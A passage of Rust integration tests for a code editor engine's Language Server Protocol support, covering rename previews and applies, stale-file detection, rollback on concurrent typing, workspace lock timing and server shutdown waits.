    caps["renameProvider"] = json!(true);
    let range = |line: u32, a: u32, b: u32| json!({"start": {"line": line, "character": a}, "end": {"line": line, "character": b}});
    let script = json!({"capabilities": caps, "on": {"textDocument/rename": {"result": {"changes": {
        "{{uri}}": [{"range": range(0, 0, 3), "newText": "renamed"}],
        "{{root}}/b.py": [{"range": range(0, 0, 3), "newText": "renamed"}],
    }}}}});
    let fx = LspFx::new(&script);
    fs::write(fx.project.root().join("b.py"), "pri\n").unwrap();
    let (buffer, revision) = fx.project.open("a.py");
    let client = fx.start();
    let end = Instant::now() + LSP_LONG;
    while !fx.record_has("textDocument/didOpen") {
        assert!(Instant::now() < end, "never opened");
        send(LSP_WAIT, fx.project.id, 0, json!({"timeoutMs": 50}));
    }
    let rename = |revision: u64| {
        let ticket = lsp_request(
            &fx,
            buffer,
            revision,
            json!({"rename": {"newName": "renamed"}}),
        );
        let event = lsp_answer(fx.project.id, ticket);
        assert_eq!(event["type"], "result", "{event}");
        let result = event["result"].clone();
        assert_eq!(
            result.as_object().unwrap().len(),
            1,
            "only the handle: {result}"
        );
        result["edit"].as_str().unwrap().to_string()
    };
    let handle = rename(revision);
    let out = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let preview = out.json();
    assert_eq!(
        (preview["fileCount"].clone(), preview["editCount"].clone()),
        (json!(2), json!(2))
    );
    assert!(
        !preview
            .to_string()
            .contains(&fx.home().display().to_string())
    );
    let out = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle}));
    assert_eq!(out.json()["code"], "badRequest", "used");
    let apply = json!({"preview": preview["preview"]});
    let out = send(LSP_APPLY, fx.project.id, 0, apply.clone());
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let files = out.json()["files"].as_array().unwrap().clone();
    let a = files.iter().find(|f| f["path"] == "a.py").unwrap();
    assert_eq!(a["buffer"], buffer);
    let revision = a["revision"].as_u64().unwrap();
    assert_eq!(fx.project.text(buffer)[0], "renamed");
    assert_eq!(
        fs::read_to_string(fx.project.root().join("b.py")).unwrap(),
        "renamed\n"
    );
    assert_eq!(
        send(LSP_APPLY, fx.project.id, 0, apply).json()["code"],
        "badRequest",
        "used"
    );

    // b.py written after the server's copy was made (its sync): stale at the preview.
    fs::write(fx.project.root().join("b.py"), "pri\n").unwrap();
    let handle = rename(revision);
    let out = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle}));
    assert_eq!(
        out.json()["code"],
        "stale",
        "{}",
        String::from_utf8_lossy(&out.bytes)
    );
    assert_eq!(out.json()["detail"]["paths"], json!(["b.py"]));

    // A stopped server's edit is gone.
    let handle = rename(revision);
    assert_eq!(
        send(LSP_STOP, fx.project.id, 0, json!({"client": client})).status,
        OK
    );
    let out = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle}));
    assert_eq!(out.json()["code"], "badRequest");
    assert_eq!(fx.project.text(buffer)[0], "renamed");
}

/// Task 8a: SE_LSP_APPLY holds the workspace lock only for in-memory work: typing in another
/// file stays fast while an apply writes a closed file (a large one).
#[test]
fn lsp_apply_never_holds_typing_for_its_writes() {
    let _g = serial();
    let mut caps = basic_capabilities();
    caps["renameProvider"] = json!(true);
    let range = |line: u32, a: u32, b: u32| json!({"start": {"line": line, "character": a}, "end": {"line": line, "character": b}});
    let script = json!({"capabilities": caps, "on": {"textDocument/rename": {"result": {"changes": {
        "{{root}}/big.py": [{"range": range(0, 0, 1), "newText": "y"}],
    }}}}});
    let fx = LspFx::new(&script);
    let big = "x = 1\n".repeat(2 << 20);
    fs::write(fx.project.root().join("big.py"), &big).unwrap();
    fs::write(fx.project.root().join("t.py"), "\n").unwrap();
    let (buffer, revision) = fx.project.open("a.py");
    let (typed, mut typed_revision) = fx.project.open("t.py");
    fx.start();
    let end = Instant::now() + LSP_LONG;
    while !fx.record_has("textDocument/didOpen") {
        assert!(Instant::now() < end, "never opened");
        send(LSP_WAIT, fx.project.id, 0, json!({"timeoutMs": 50}));
    }
    let ticket = lsp_request(&fx, buffer, revision, json!({"rename": {"newName": "y"}}));
    let event = lsp_answer(fx.project.id, ticket);
    let handle = event["result"]["edit"].as_str().unwrap().to_string();
    let preview = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle})).json();
    let id = fx.project.id;
    let apply = json!({"preview": preview["preview"]});
    let worker = std::thread::spawn(move || send(LSP_APPLY, id, 0, apply).status);
    let mut slowest = Duration::ZERO;
    while !worker.is_finished() {
        let started = Instant::now();
        let out = send(
            COMMAND,
            id,
            0,
            json!({"buffer": typed, "revision": typed_revision, "selections": [caret_json(0, 0)],
                "command": {"insert": {"text": "a"}}}),
        );
        assert_eq!(out.status, OK);
        typed_revision = out.json()["revision"].as_u64().unwrap();
        slowest = slowest.max(started.elapsed());
    }
    assert_eq!(worker.join().unwrap(), OK);
    assert!(
        slowest < Duration::from_millis(250),
        "typing took {slowest:?}"
    );
    assert!(
        fs::read_to_string(fx.project.root().join("big.py"))
            .unwrap()
            .starts_with("y = 1")
    );
}

/// Fix round 1 (I1, review m10): the open buffer moves after the closed files were checked and
/// before the last check (here, typed in at the moment the apply writes): the apply is `stale`,
/// the closed file it wrote is put back, and the buffer holds only the person's typing.
#[test]
fn lsp_apply_puts_back_written_files_when_a_buffer_moves() {
    let _g = serial();
    let mut caps = basic_capabilities();
    caps["renameProvider"] = json!(true);
    let range = |line: u32, a: u32, b: u32| json!({"start": {"line": line, "character": a}, "end": {"line": line, "character": b}});
    let script = json!({"capabilities": caps, "on": {"textDocument/rename": {"result": {"changes": {
        "{{uri}}": [{"range": range(0, 0, 3), "newText": "renamed"}],
        "{{root}}/b.py": [{"range": range(0, 0, 3), "newText": "renamed"}],
    }}}}});
    let fx = LspFx::new(&script);
    fs::write(fx.project.root().join("b.py"), "pri\n").unwrap();
    let (buffer, revision) = fx.project.open("a.py");
    fx.start();
    let end = Instant::now() + LSP_LONG;
    while !fx.record_has("textDocument/didOpen") {
        assert!(Instant::now() < end, "never opened");
        send(LSP_WAIT, fx.project.id, 0, json!({"timeoutMs": 50}));
    }
    let ticket = lsp_request(
        &fx,
        buffer,
        revision,
        json!({"rename": {"newName": "renamed"}}),
    );
    let handle = lsp_answer(fx.project.id, ticket)["result"]["edit"]
        .as_str()
        .unwrap()
        .to_string();
    let preview = send(LSP_PREVIEW_EDIT, fx.project.id, 0, json!({"edit": handle})).json();
    let project = fx.project.id;
    senko_code_engine::hooks::__set_hook(Some(Box::new(move |at| {
        if at == "apply-write" {
            let edit = json!({"buffer": buffer, "edits": [insert((1, 0), "typed ")]});
            assert_eq!(send(EDIT, project, revision, edit).status, OK);
        }
    })));
    let out = send(
        LSP_APPLY,
        project,
        0,
        json!({"preview": preview["preview"]}),
    );
    senko_code_engine::hooks::__set_hook(None);
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("stale")),
        "{}",
        String::from_utf8_lossy(&out.bytes)
    );
    assert_eq!(
        fs::read_to_string(fx.project.root().join("b.py")).unwrap(),
        "pri\n"
    );
    assert_eq!(fx.project.text(buffer), ["pri", "typed second line", ""]);
}

/// `SE_LSP_STOP` with `waitMs`: answers `{"closed": true}` only once the server's connection
/// has closed on its machine (its process has ended there); `waitMs` 0 (or none) answers at
/// once with no bytes, as before; out of range is `badRequest`.
#[test]
fn lsp_stop_waits_for_the_machine_side_close() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let client = fx.start();
    let pid = *fx.pids().last().unwrap();
    assert!(lsp_alive(pid));
    for bad in [
        json!({"client": client, "waitMs": 5001}),
        json!({"client": client, "waitMs": -1}),
    ] {
        let out = send(LSP_STOP, fx.project.id, 0, bad.clone());
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    let out = send(
        LSP_STOP,
        fx.project.id,
        0,
        json!({"client": client, "waitMs": 5000}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json(), json!({"closed": true}));
    assert!(
        !lsp_alive(pid),
        "closed only once the process on the machine has ended"
    );

    // waitMs 0: unchanged (no bytes, at once).
    let client = fx.start();
    let started = Instant::now();
    let out = send(
        LSP_STOP,
        fx.project.id,
        0,
        json!({"client": client, "waitMs": 0}),
    );
    assert_eq!((out.status, out.bytes.len()), (OK, 0));
    assert!(started.elapsed() < Duration::from_millis(500));
}

/// A server that never answers `shutdown`: the stop's wait answers `closed: false` at its cap,
/// and `closed: true` once the forced close (about 2 s) has ended it on the machine.
#[test]
fn lsp_stop_wait_covers_a_server_that_ignores_shutdown() {
    let _g = serial();
    let mut script = basic_script();
    script["on"]["shutdown"] = json!({"delayMs": 60000, "result": null});
    let fx = LspFx::new(&script);
    let client = fx.start();
    let pid = *fx.pids().last().unwrap();
    let started = Instant::now();
    let out = send(
        LSP_STOP,
        fx.project.id,
        0,
        json!({"client": client, "waitMs": 300}),
    );
    assert_eq!(
        out.json(),
        json!({"closed": false}),
        "{}",
        String::from_utf8_lossy(&out.bytes)
    );
    assert!(started.elapsed() >= Duration::from_millis(250));
    let out = send(
        LSP_STOP,
        fx.project.id,
        0,
        json!({"client": client, "waitMs": 5000}),
    );
    assert_eq!(
        out.json(),
        json!({"closed": true}),
        "{}",
        String::from_utf8_lossy(&out.bytes)
    );
    assert!(
        started.elapsed() >= Duration::from_millis(1500),
        "after the forced close"
    );
    assert!(!lsp_alive(pid));
}

/// `SE_CLOSE_PROJECT` waits (boundedly) for its servers' connections to close on their
/// machines: when it returns, the server's process there has ended.
#[test]
fn lsp_project_close_waits_for_its_servers() {
    let _g = serial();
    let mut fx = LspFx::new(&basic_script());
    fx.start();
    let pid = *fx.pids().last().unwrap();
    assert!(lsp_alive(pid));
    assert_eq!(call(CLOSE_PROJECT, fx.project.id, 0, &[]).status, OK);
    assert!(!lsp_alive(pid), "the server outlived its project's close");
    fx.project.id = 0;
}
